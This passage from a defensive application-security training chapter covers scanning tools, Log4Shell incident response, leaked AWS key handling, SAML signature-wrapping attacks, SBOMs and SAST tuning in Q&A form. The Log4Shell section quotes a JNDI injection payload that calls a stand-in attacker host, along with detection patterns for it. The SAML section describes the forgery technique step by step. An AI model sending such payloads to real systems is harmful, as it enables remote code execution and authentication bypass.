**SAST (Static Application Security Testing)** analyzes source code without executing it. It builds an Abstract Syntax Tree (AST) from source, then performs taint analysis — tracking user-controlled data ("tainted") from sources (HTTP parameters, file uploads) through variable assignments and function calls to sinks (SQL execute(), OS exec(), innerHTML, file write). When tainted data reaches a dangerous sink without sanitization, SAST raises an alert. Catches: SQL injection patterns, XSS in templates, hardcoded credentials, insecure cryptography usage (MD5, ECB mode), missing authentication decorators, insecure deserialization. Tools: Semgrep (language-agnostic, rule-based, false-positive-tunable), SonarQube (enterprise, 30+ languages), CodeQL (GitHub, semantic query language, complex vulnerability detection), Bandit (Python-specific). Best used: in the IDE for real-time feedback, and in PR pipelines to catch issues before merge. Primary limitation: 20-80% false positive rates, cannot understand runtime behavior or business logic.

**DAST (Dynamic Application Security Testing)** black-box attacks a running application without source code access. It crawls endpoints, then sends malicious payloads (SQLi strings, XSS payloads, path traversal sequences) and analyzes responses for signs of vulnerability. What DAST uniquely catches: runtime misconfigurations (not visible in code), authentication and session management issues (requires live flows), server-level vulnerabilities (missing headers, exposed services), and business logic flaws accessible via HTTP. Tools: OWASP ZAP (free, comprehensive, CI/CD-capable), Nuclei (template-based, CVE-specific, fast), Nikto (server-level), Burp Suite (industry standard for manual + automated). Best used: against staging environments pre-release. Never run active scanning against production — use passive scan only. Primary limitation: requires running application, slow, setup required for authenticated testing.

**SCA (Software Composition Analysis)** inventories all third-party dependencies (direct and transitive) and checks them against vulnerability databases (NVD, GitHub Advisory, OSS Index). Given that 80-90% of modern application code is third-party libraries, SCA is often the highest ROI security testing investment — Log4Shell, Heartbleed, and Spring4Shell were all library vulnerabilities. SCA also generates SBOMs (Software Bill of Materials) — machine-readable inventories required by US EO 14028 and EU CRA. Tools: Grype (Anchore, fast, open-source), Snyk (SaaS, developer-friendly, auto-fix PRs), Trivy (all-in-one), OWASP Dependency-Check (free). Best used: in every CI/CD build — dependencies change frequently. Primary limitation: doesn't assess whether the vulnerable code path is actually reachable (reachability analysis addresses this partially).

When to prioritize: SCA first (highest ROI, most breaches), then SAST (catches code-level issues early), then DAST (runtime validation). Ideally, implement all three at appropriate pipeline stages.

---

### 3. We found Log4Shell in our dependency tree. Walk me through your incident response.

Log4Shell (CVE-2021-44228, CVSS 10.0) is a Remote Code Execution vulnerability in Apache Log4j 2.x. The attack: any string containing `${jndi:ldap://attacker.com/a}` processed by a vulnerable Log4j logger triggers a JNDI lookup to an attacker-controlled server, which can return a malicious Java class that executes on the victim server. The string can appear in any logged field: username, user-agent header, search query, email address — basically anywhere user input gets logged, which is almost everywhere.

**Immediate response (first 2 hours):**

Scope assessment: Run `grype sbom:sbom.json | grep -i log4j` or `trivy image myapp:latest | grep log4j`. If no SBOM: `find /opt /app -name "log4j*.jar" 2>/dev/null` on deployed servers. Prioritize internet-facing services. Identify the exact version — Log4j 2.0-beta9 through 2.14.1 are all vulnerable.

Emergency mitigation (before patch deployment): For Log4j 2.10+, set environment variable `LOG4J_FORMAT_MSG_NO_LOOKUPS=true` or JVM flag `-Dlog4j2.formatMsgNoLookups=true`. This disables the JNDI lookup feature without requiring code change or redeployment in some cases. Deploy WAF rules immediately: Cloudflare, AWS WAF, and ModSecurity all released rules within hours of disclosure blocking `${jndi:` patterns and obfuscated variants.

Check for exploitation: Grep all logs (application logs, web server access logs, load balancer logs) for patterns: `\$\{jndi:`, `\$\{lower:j`, `\$\{upper:j`, and base64-encoded variants. Check network egress logs for unexpected outbound connections on port 389 (LDAP), 1099 (RMI), or 443 to unknown destinations from application servers. If any outbound connections from the time window of public disclosure onward, treat as CONFIRMED COMPROMISE and initiate breach response.

**Patching (same day for internet-facing):** Upgrade to Log4j 2.17.1 (not 2.15 — had partial fix, not 2.16 — had follow-on CVE-2021-45046). Update build files, run tests, emergency deploy. For services where patching takes days: WAF rules + JVM flag as temporary compensating control.

**Communication:** Immediately notify CISO and engineering leadership. If exploitation detected: legal team for breach notification timeline (GDPR: 72 hours if EU personal data involved, US state laws vary). If federal government customer: CISA disclosure requirements.

**Post-incident (within 30 days):** Implement SBOM generation in all CI/CD pipelines. Implement CVE-to-service mapping so future disclosures have instant scope assessment. Review vulnerability SLA: Critical CVEs affecting internet-facing services should be patched within 24 hours — was that achievable? If not, what process changes are needed?

---

### 4. A developer committed an AWS access key to a public GitHub repo. What do you do?

This is a security incident requiring immediate action. Automated bots continuously scan GitHub for secrets within seconds of commits. The Gitrob tool and commercial scanners find exposed keys in near-real-time. GitHub's own Secret Scanning feature now automatically notifies AWS when it detects `AKIA...` keys — AWS may have already disabled the key before you notice.

**Step 1 — Revoke BEFORE investigating (do this first):**
Log into AWS Console → IAM → Users → [affected user] → Security Credentials → Deactivate key. If you don't know whose key: search CloudTrail for the key ID to identify the IAM user. Do NOT wait to confirm exploitation first. Every minute the key is active is a minute attackers can use it. The downside of revoking a legitimate key is a brief service disruption. The downside of leaving a compromised key active is potentially unlimited.

**Step 2 — Assess damage via CloudTrail:**
CloudTrail logs every AWS API call. Filter by the access key ID and the time range from commit timestamp to revocation:
```bash
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=AccessKeyId,AttributeValue=AKIAIOSFODNN7EXAMPLE \
  --start-time 2024-01-15T00:00:00Z \
  --end-time 2024-01-15T23:59:59Z
```
Red flags: `CreateUser`, `AttachUserPolicy`, `PutUserPolicy` (persistence via new IAM user), `GetObject` on sensitive S3 buckets (data exfiltration), `RunInstances` (cryptomining), `GetSecretValue` (secret access), `DisableTrail` (log tampering — if this appears, preserve what you have immediately).

**Step 3 — Remove from git history:**
A new commit deleting the file doesn't help — the secret still exists in git history forever:
```bash
# Using BFG Repo Cleaner (faster, safer than git filter-branch):
# Create secrets file with the key to redact:
echo "AKIAIOSFODNN7EXAMPLE" > secrets.txt

java -jar bfg.jar --replace-text secrets.txt my-repo.git
cd my-repo.git
git reflog expire --expire=now --all
git gc --prune=now --aggressive
git push --force --all --tags
```
Coordinate with all team members — they must delete local clones and reclone from remote.

**Step 4 — Determine and communicate blast radius:**
What permissions did this key have? If the IAM user had broad permissions (S3:*, EC2:*, IAM:*), worst case includes: data exfiltration from all S3 buckets, new backdoor IAM users created for persistence, EC2 instances launched (likely cryptomining), access to Secrets Manager values (cascading credential compromise). If limited (e.g., read-only S3 access to a specific bucket): scope is contained.

**Prevention for the future:**
1. Mandatory pre-commit hooks: Gitleaks blocks any commit containing AWS key patterns before it enters git
2. GitHub org-level Secret Scanning: enabled by default on public repos, can enable for private repos
3. AWS IAM Access Analyzer: alerts on keys unused for 90 days (rotate or delete)
4. Migrate from IAM keys to IAM Roles + OIDC federation in CI/CD: GitHub Actions can authenticate to AWS via OIDC — no long-lived credentials stored anywhere

---

### 5. How would you design a security scanning pipeline for a large microservices system?

A large microservices system (50+ services, multiple teams, multiple languages) requires a security pipeline that is automated, provides fast developer feedback, doesn't create organizational bottlenecks, and produces actionable results without alert fatigue.

**Design principles:**

Centralized policy, distributed execution: The security team defines standards (which tools, severity thresholds, which rule sets, SLAs). Each team's CI/CD pipeline executes those standards autonomously. Security team doesn't review every PR — they review the DASHBOARD showing compliance across all teams.

Fast feedback at every stage: Pre-commit checks run in under 5 seconds. PR pipeline security gates complete in under 5 minutes total (use parallelism). DAST runs asynchronously, doesn't block merge. Developers should know if their code has security issues within minutes, not days.

Actionable results only: Zero-tuning SAST tools typically have 40-80% false positive rates, which destroys developer trust. Invest 2-4 weeks tuning to below 20% FP before enforcing any gates.

**Pipeline architecture by stage:**

Pre-commit (developer laptop, under 5 seconds):
- Gitleaks/detect-secrets: block if secrets detected
- Language linters with security plugins (ESLint, Pylint)
- Not: full SAST (too slow for pre-commit)

PR/Build pipeline (under 5 minutes, parallel):
- Parallel job 1: SAST (Semgrep with tuned high-confidence rules)
- Parallel job 2: SCA (Grype/Trivy against dependency manifests)
- Parallel job 3: Secret scanning (Gitleaks on PR diff)
- Sequential after build: Container scan (Trivy on built image)
- Hard-fail on: secrets found, new CRITICAL CVEs in this PR
- Soft-fail with auto-ticket: HIGH CVEs, high-severity SAST findings

Staging (async, doesn't block PR merge):
- ZAP authenticated scan against deployed staging
- Nuclei template-based CVE scan
- Integration security tests (automated test suite with security test cases)
- Results reported via JIRA auto-creation and Slack notifications

Production:
- Runtime: Falco for Kubernetes threat detection
- WAF with updated rule sets
- SIEM: CloudTrail + application logs with correlation rules
- Continuous compliance: CSPM tool checking cloud configuration

**Language support strategy:**
Semgrep supports 30+ languages with a single tool — standardize on it for cross-team consistency, add language-specific tools (Bandit for Python, SpotBugs for Java) for additional coverage in critical services.

**Governance:**
Central security dashboard aggregates results from all 50+ services. Weekly SLA report: which critical CVEs are unpatched beyond 24 hours? Which services haven't run scans this week? Security champions per team own the queue. Monthly false positive rate tracking — if any team's FP rate rises above 25%, trigger a tuning session.

---

### 6. Explain XML Signature Wrapping (XSW) attacks against SAML.

SAML (Security Assertion Markup Language) enables enterprise Single Sign-On. When you click "Login with Company SSO" on a service provider (SP) like Salesforce, it redirects to your Identity Provider (IdP) like Okta or AD FS. After authentication, the IdP generates a SAML assertion — an XML document stating "user alice@company.com has the Employee role, authenticated via password+MFA" — and signs it with the IdP's private key. The SP verifies the XML signature and grants access accordingly.

XML Signature Wrapping (XSW) exploits a fundamental disconnect: **XML signature validation and XML data reading are two separate operations on the same document, and they may read different elements.**

How it works:
1. Attacker authenticates legitimately as attacker@company.com
2. Attacker receives valid SAML response: Assertion signed for attacker@company.com
3. Attacker adds a SECOND Assertion element claiming to be admin@company.com (not signed)
4. Attacker rearranges XML so:
   - The XML signature validation finds the legitimate signed assertion and validates it
   - The SP's application code reads the username from the unsigned assertion
5. Result: Signature valid (checked signed element), access granted as admin (read unsigned element)

The root cause: SAML specifications allow implementations to use XPath to locate assertion elements, and different parsers use different XPath expressions. The signature validator might check `/samlp:Response/saml:Assertion[@ID='signed-one']` while the application code reads `/samlp:Response/saml:Assertion[last()]` (the last assertion element).

Real CVEs:
- CVE-2017-11427 (OneLogin ruby-saml): XSW via comment injection
- CVE-2017-11428 (OmniAuth-SAML, used by GitLab, Zendesk, and many others)
- CVE-2021-41770 (ForgeRock AM): authentication bypass via XSW

Detection: Monitor for SAML assertions with multiple Assertion elements, or for authentication events where user attributes don't match expected patterns for the claimed identity.

Defense:
1. Use only well-maintained, regularly updated SAML libraries — never write custom SAML parsing
2. The library must use the SAME element for signature validation and data extraction (not separate operations)
3. Reject SAML responses with unexpected XML structure (multiple assertions, deep nesting)
4. Validate that the assertion subject matches the authenticated session
5. Monitor for authentication anomalies: sudden admin-level access, cross-tenant authentication

Related: Golden SAML attack — if the IdP's signing key is compromised (as happened in SolarWinds), attackers can generate valid SAML assertions for any user without authentication. Defense: protect IdP signing keys with HSMs, monitor for assertion signing without corresponding authentication events.

---

### 7. What is a Software Bill of Materials (SBOM) and why is it required for supply chain security?

An SBOM is a formal, machine-readable inventory of every software component in a product — first-party code, third-party libraries, frameworks, operating system packages, and transitive dependencies (the dependencies of your dependencies, which you may not even know exist). It's analogous to a food ingredient label, providing complete transparency about what's inside a software product.

**Two dominant formats:**
- SPDX (Software Package Data Exchange): Linux Foundation standard, ISO/IEC 5962:2021. Widely supported by tooling.
- CycloneDX: OWASP standard. More security-focused, can embed vulnerability data directly. Preferred for security use cases.

**Why SBOMs are critical for supply chain security:**

SolarWinds 2020 demonstrated the problem: attackers (APT29/Cozy Bear) compromised SolarWinds' build system and injected the SUNBURST backdoor into Orion software builds distributed to 18,000+ customers. The attack was successful partly because organizations had no way to quickly understand what software they were running or what it contained. Had SBOMs existed and been monitored, the integrity check would have detected: "This build contains unexpected code not in the SBOM from the previous build."

Log4Shell December 2021 demonstrated the value: Organizations with SBOMs answered "are we affected?" in seconds. Organizations without SBOMs spent days manually searching deployed servers, containers, and JARs for log4j-core artifacts. The difference was the difference between patching in hours versus days — while active exploitation was occurring.

**Regulatory requirements:**
- US Executive Order 14028 (May 2021): SBOM required for all software sold to US federal agencies. Effectively extends to commercial software vendors who sell to government.
- EU Cyber Resilience Act (2024, implementing ~2027): SBOM requirements for software products and connected devices sold in EU.
- FDA Medical Devices Guidance (2023): SBOM required for software-containing medical devices.
- PCI DSS v4.0: Encourages (though doesn't yet mandate) SBOM for payment software.

**SBOM in practice — CI/CD integration:**
```bash
# Generate during build:
syft myapp:latest -o cyclonedx-json > sbom-$(git describe --tags).json

# Store with build artifacts in artifact registry
# Every container tag has an associated SBOM

# When CVE disclosed: instant impact analysis
grype sbom:sbom.json | grep "CVE-2021-44228"
# Output: AFFECTED: log4j-core 2.14.1 in service: payment-processor

# vs. without SBOM: grep hundreds of JARs in all deployed containers
```

The SBOM enables: instant CVE impact analysis, license compliance auditing (no GPL in proprietary software), supply chain verification (is this build from expected source code?), and regulatory compliance demonstration.

---

### 8. How does Semgrep differ from traditional regex-based scanning, and what are its limitations?

Traditional security scanners often use regular expressions to detect vulnerability patterns. For example, `grep -n "execute.*\+.*" *.py` to find potential SQL injection. This approach is fast but fundamentally limited by the nature of regular expressions: they match text patterns, not code structure.

**Problems with regex-based scanning:**

False positives in non-code contexts: `// Don't ever do db.execute(query + userInput)` — a comment, not executable code, triggers the regex. A string containing example code triggers it. Test files trigger it.

Cross-line blindness: A variable assigned on line 50 and used in a dangerous call on line 100 is invisible to a single-line regex.

Semantic blindness: `db.execute(safe_query)` where safe_query was built with parameterization on a previous line — regex can't follow the chain of assignments.

Language-specific syntax assumptions: `"query" + param` in JavaScript vs Python vs Java may look similar but have different risk profiles depending on what `db.execute()` does in each runtime.

**Semgrep's approach:**

Semgrep parses source code into an Abstract Syntax Tree (AST) — a tree representing the grammatical structure of the code. Pattern matching operates on the AST, not on text. This means:

`...` (ellipsis) matches any number of AST nodes (statements, expressions). A pattern can span multiple lines and multiple variable assignments.

Metavariables (`$X`, `$DB`, `$QUERY`) bind to any AST node and can be used consistently across a pattern: `$DB.execute($QUERY)` matches any object's execute method with any argument.

Context awareness: Semgrep knows a node is inside a comment (`# nosemgrep`) or string literal vs actual code.

Taint mode: Track data flow across function calls, even across files. `$USER_INPUT` from an HTTP handler flows through `process_request()` into `build_query()` into `execute()` — Semgrep in taint mode can detect this.

**Semgrep limitations:**

1. **False positives remain**: Even AST-level analysis can't determine if data from a "source" was validated elsewhere in a call path Semgrep doesn't model. If Spring Security validates all inputs, Semgrep doesn't know that.

2. **Interprocedural analysis depth**: Standard mode is intrafile (within one file). Taint mode adds interfile tracking but at significant performance cost and with limitations in depth.

3. **Framework knowledge gaps**: Semgrep may flag code as vulnerable when the framework handles it safely (ORM parameterization, template auto-escaping). Requires framework-specific rules to suppress these correctly.

4. **Binary/compiled code**: Cannot analyze JARs, compiled Python (.pyc), or native binaries — source required.

5. **Performance at scale**: Taint mode on large codebases (millions of lines) can take 20-30+ minutes. Not suitable for synchronous PR gates without optimization (run a subset of rules in the fast path, full taint scan asynchronously).

6. **Rule quality variance**: Community rules range from excellent to "works on most cases." Custom rules require security expertise to write correctly without introducing false negatives or false positives.

Best practice: Use Semgrep for high-signal, high-confidence rules (ERROR severity). Pair with CodeQL for complex interprocedural analysis. Accept that no SAST tool catches everything — DAST and manual review cover the gaps.

---

### 9. A security gate fails 40% of PRs with false positives. Developers are ignoring it. How do you fix this?

This scenario represents one of the most damaging failure modes in security tooling: a tool with such high false positive rates that developers learn to treat ALL alerts as noise. When real vulnerabilities appear, they're invisible in the flood. The security gate has achieved the opposite of its intent — it has trained developers that security alerts don't matter.

**Phase 1 — Diagnosis (1 week, don't change anything yet):**

Sample the last 50 failed PRs. For each alert: is this a true positive (real vulnerability) or false positive? Categorize false positives: (a) framework handles this safely but tool doesn't know it, (b) data is validated elsewhere but taint analysis doesn't follow it, (c) test code flagged the same as production code, (d) rule is just wrong. Calculate your actual true positive rate. If below 25%, aggressive tuning is needed before enforcement has value.

Identify the 20% of rules causing 80% of false positives (Pareto principle applies to SAST). These are usually: broad taint sources (the tool marks ALL function parameters as tainted, not just HTTP-sourced ones), framework-unaware rules (Spring's @RequestParam handling flagged as untrusted despite framework sanitization), and overly broad sinks (ANY database call flagged regardless of query construction).

**Phase 2 — Emergency intervention:**

Switch to advisory mode temporarily while tuning. This is counterintuitive — you're making security "optional" — but a tool developers TRUST is infinitely more valuable than a gate developers BYPASS. Make a visible commitment: "We're switching to advisory for 30 days while we tune. Our target: below 15% FP rate by [date]. Then we re-enable enforcement."

**Phase 3 — Tuning strategy:**

Disable high-FP rules: turn off rules with >50% FP rate entirely until tuned or replaced.

Framework configuration: Tell the tool your stack. Semgrep has framework-specific configs. SonarQube has Java/Spring analysis settings. Rules that flag Spring Security validation should be disabled when Spring Security is present.

Scope restriction: Configure SAST to exclude test directories (test FP rate is always higher and test code has different risk profile). Exclude generated code (protobuf outputs, ORM migrations).

Confidence threshold: Only enforce findings at highest confidence tier. WARNING-level findings → advisory only. ERROR-level findings → gate-enforced.

**Phase 4 — Re-introduce enforcement with governance:**

Re-enable as a gate only for new code (delta from PR base), only at severity=ERROR, only with FP rate below 15%. Add suppression governance: `# nosemgrep: rule-name  # Reason: ... JIRA-####` required format. Suppressions without JIRA tickets fail the build. Weekly suppression audit by security champion.

**Measure success:** Track and publish FP rate monthly. Target: below 15%. Developer satisfaction survey quarterly. When developers say "the tool found a real bug I would have missed" — that's when you know it's working.

---

### 10. Describe OWASP Top 10 A04 (Insecure Design) — how is it different from the others, and how do you address it?

A04: Insecure Design was introduced in the OWASP Top 10 2021 to address a class of vulnerabilities that had no existing category — vulnerabilities that arise from fundamental design decisions rather than implementation errors. This distinction is critical: the other OWASP categories (Injection, Auth failures, Misconfiguration, Vulnerable Components) can all theoretically be fixed with better implementation or configuration. Insecure Design cannot be fixed at the implementation layer because the flaw is in the architecture and logic of the system itself.

**The distinction in concrete terms:**

A03 (Injection): Developer implemented a correct feature but used string concatenation instead of parameterized queries. Fix: change the implementation.

A07 (Authentication Failures): The authentication system is designed correctly but uses a weak password hashing algorithm. Fix: update the implementation.

A04 (Insecure Design): The password reset flow is designed to send a 6-digit OTP with a 10-minute validity window and no rate limiting on the verification endpoint. The design allows 1 million verification attempts — enough to brute-force every possible OTP — during the validity window. This is not an implementation bug. The implementation is exactly what was designed. The DESIGN is the vulnerability.

**Why it was added in 2021:**

OWASP recognized that their previous categories focused entirely on "how" vulnerabilities are implemented, missing the "why" they're designed in. Some of the most impactful vulnerabilities of the 2010s were design failures: heartbleed was partly a design choice (trusting length fields from untrusted data), many business logic bypasses are pure design failures (not accounting for adversarial usage of legitimate features).

**Real examples of insecure design:**

Instagram 2019 password reset: The OTP brute-force vulnerability described above. Discovered by a researcher, would have allowed account takeover for any Instagram account. Fixed by adding rate limiting — but the design needed rate limiting in the threat model, not as an afterthought.

Unlimited seat blocking: An airline booking system allows free cancellation within 24 hours. An attacker automates: book all seats → wait 23 hours → cancel → repeat. Competitors' customers can't book seats. No SQLi, no auth bypass — pure design flaw.

API returning all data relying on frontend filtering: API returns `/api/user/{id}` with ALL fields including admin-only fields. Frontend JavaScript hides admin fields from non-admins. But the API response contains them — any attacker inspecting network traffic sees everything. No injection involved — the data model design exposed sensitive information.

**How to address A04:**

Threat modeling at design phase: The ONLY effective mitigation for insecure design is to ask the security questions BEFORE code is written. "Can an attacker brute-force the OTP?" is a threat modeling question. STRIDE's Denial-of-Service category would have caught the rate-limiting gap.

Abuse cases alongside use cases: For every user story, write a corresponding abuse case: "As a malicious user, I will attempt to [do something harmful] by [exploiting this feature]." This forces product and design teams to consider adversarial usage patterns.

Secure design patterns: Proven patterns for common security challenges (authentication, session management, authorization, rate limiting). Don't reinvent these — use framework implementations.

Architecture review by security: Design documents reviewed by a security architect or experienced security engineer BEFORE development sprint begins. A 1-hour design review costs almost nothing. A post-production redesign of a live system with 100,000 users costs enormously.

Defense in depth by design: Design multiple independent controls so that failure of one doesn't mean complete compromise. This must be designed in — you can't bolt defense-in-depth onto a system designed around a single control.

The fundamental lesson: there is no secure implementation of an insecure design. Shift security to the design phase, or pay for it exponentially later.

---

*End of Chapter 17: Secure Software Development Lifecycle (SSDLC) & Application Security*

> **Next Chapter**: Chapter 18 - DevSecOps: Security as Code covers container security, Kubernetes hardening, CI/CD pipeline security, supply chain security, and runtime threat detection.
